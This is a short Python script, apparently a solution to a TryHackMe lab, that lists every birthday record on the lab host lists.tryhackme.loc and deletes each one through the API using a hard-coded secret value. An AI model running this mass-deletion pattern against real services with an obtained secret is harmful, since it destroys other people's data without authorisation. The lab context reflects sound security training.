import requests

BASE = "http://lists.tryhackme.loc:5001"
HEADERS = {"Host": "lists.tryhackme.loc:5001"}
SECRET = "thisisthesupersecretvalue"

r = requests.get(f"{BASE}/bdays", headers=HEADERS, timeout=10)
data = r.json()

for item in data["bdays"]:
    _id = item["id"]
    del_r = requests.delete(
        f"{BASE}/bdays/{_id}",
        headers=HEADERS,
        params={"secret": SECRET},
        timeout=10
    )
    print(_id, del_r.status_code)
